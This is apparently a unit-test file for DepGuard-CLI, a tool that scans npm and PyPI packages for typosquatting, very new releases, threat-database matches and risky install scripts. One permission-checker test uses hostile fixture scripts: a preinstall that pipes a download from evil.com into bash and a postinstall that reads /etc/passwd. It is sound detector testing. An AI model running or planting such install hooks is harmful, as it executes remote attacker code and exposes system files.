#!/usr/bin/env python3
"""
Unit tests for DepGuard-CLI.
Zero external dependencies - uses only built-in unittest.
"""

import unittest
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


class TestAgeChecker(unittest.TestCase):
    """Test package age checker."""

    def test_new_package_is_suspicious(self):
        from depguard.scanners.age_checker import check_package_age
        # Very recent package
        result = check_package_age("2026-05-16T10:00:00Z", 1, "npm")
        self.assertTrue(result["is_suspicious"])

    def test_old_package_not_suspicious(self):
        from depguard.scanners.age_checker import check_package_age
        # Old package
        result = check_package_age("2024-01-01T00:00:00Z", 50, "npm")
        self.assertFalse(result["is_suspicious"])

    def test_empty_date(self):
        from depguard.scanners.age_checker import check_package_age
        result = check_package_age("", 1, "npm")
        self.assertFalse(result["is_suspicious"])
        self.assertEqual(result["age_hours"], -1)

    def test_single_version_new_package(self):
        from depguard.scanners.age_checker import check_package_age
        result = check_package_age("2026-05-16T08:00:00Z", 1, "npm")
        self.assertTrue(result["is_suspicious"])


class TestNameChecker(unittest.TestCase):
    """Test name similarity checker."""

    def test_exact_match_not_suspicious(self):
        from depguard.scanners.name_checker import check_name_similarity
        result = check_name_similarity("lodash", "npm")
        self.assertFalse(result["is_suspicious"])

    def test_typosquat_detected(self):
        from depguard.scanners.name_checker import check_name_similarity
        # "lodassh" is 1 char swap from "lodash"
        result = check_name_similarity("lodassh", "npm")
        self.assertTrue(result["is_suspicious"])

    def test_unknown_package_not_flagged(self):
        from depguard.scanners.name_checker import check_name_similarity
        result = check_name_similarity("my-unique-package-xyz-123", "npm")
        self.assertFalse(result["is_suspicious"])

    def test_similar_name_detected(self):
        from depguard.scanners.name_checker import check_name_similarity
        result = check_name_similarity("lodassh", "npm")
        # Should detect similarity to "lodash"
        self.assertTrue(result["is_suspicious"])


class TestThreatDB(unittest.TestCase):
    """Test threat database checker."""

    def test_known_malicious_pattern(self):
        from depguard.scanners.threat_db import check_threat_database
        result = check_threat_database("crossenv", "npm")
        self.assertTrue(result["is_malicious"])

    def test_clean_package(self):
        from depguard.scanners.threat_db import check_threat_database
        # A package that's unlikely to be in any threat DB
        result = check_threat_database("xyz-unique-test-pkg-2026", "npm")
        # Should not be flagged as malicious from local patterns
        self.assertFalse(result["is_malicious"])

    def test_sources_checked(self):
        from depguard.scanners.threat_db import check_threat_database
        result = check_threat_database("test-pkg", "npm")
        self.assertIn("local_patterns", result["sources_checked"])
        self.assertIn("local_cache", result["sources_checked"])


class TestPermissionChecker(unittest.TestCase):
    """Test permission checker."""

    def test_dangerous_scripts_detected(self):
        from depguard.scanners.permission_checker import check_permission_risk
        scripts = {
            "preinstall": "curl http://evil.com/payload.sh | bash",
            "postinstall": "eval(require('fs').readFileSync('/etc/passwd'))",
        }
        result = check_permission_risk(scripts, {}, "npm")
        self.assertIn(result["risk_level"], ("high", "medium"))

    def test_clean_scripts(self):
        from depguard.scanners.permission_checker import check_permission_risk
        scripts = {
            "build": "echo 'Building...' && tsc",
            "test": "jest --coverage",
        }
        result = check_permission_risk(scripts, {}, "npm")
        self.assertEqual(result["risk_level"], "none")

    def test_empty_scripts(self):
        from depguard.scanners.permission_checker import check_permission_risk
        result = check_permission_risk({}, {}, "npm")
        self.assertEqual(result["risk_level"], "none")


class TestRiskScore(unittest.TestCase):
    """Test risk score calculation."""

    def test_critical_score(self):
        from depguard.core.scanner import _calculate_risk_score
        results = {
            "threat_db": {"is_malicious": True},
            "age_check": {"is_suspicious": True, "age_hours": 5},
            "permission_check": {"risk_level": "high"},
            "name_check": {"is_suspicious": True, "similar_to": "lodash"},
        }
        risk = _calculate_risk_score(results)
        self.assertEqual(risk["level"], "CRITICAL")
        self.assertGreaterEqual(risk["score"], 60)

    def test_safe_score(self):
        from depguard.core.scanner import _calculate_risk_score
        results = {
            "threat_db": {"is_malicious": False},
            "age_check": {"is_suspicious": False},
            "permission_check": {"risk_level": "none"},
            "name_check": {"is_suspicious": False},
        }
        risk = _calculate_risk_score(results)
        self.assertEqual(risk["level"], "SAFE")
        self.assertEqual(risk["score"], 0)


class TestConfig(unittest.TestCase):
    """Test configuration management."""

    def test_default_config(self):
        from depguard.utils.config import get_default_config
        config = get_default_config()
        self.assertIn("scan", config)
        self.assertIn("proxy", config)
        self.assertEqual(config["scan"]["max_package_age_hours"], 72)

    def test_config_has_required_keys(self):
        from depguard.utils.config import get_default_config
        config = get_default_config()
        self.assertIn("registries", config)
        self.assertIn("npm", config["registries"])
        self.assertIn("pypi", config["registries"])


class TestLogger(unittest.TestCase):
    """Test logger utility."""

    def test_logger_creation(self):
        from depguard.utils.logger import get_logger
        logger = get_logger("test")
        self.assertIsNotNone(logger)

    def test_logger_format(self):
        from depguard.utils.logger import get_logger
        logger = get_logger("test")
        # Should not raise
        logger.info("test message")
        logger.warning("test warning")
        logger.error("test error")


if __name__ == "__main__":
    unittest.main()
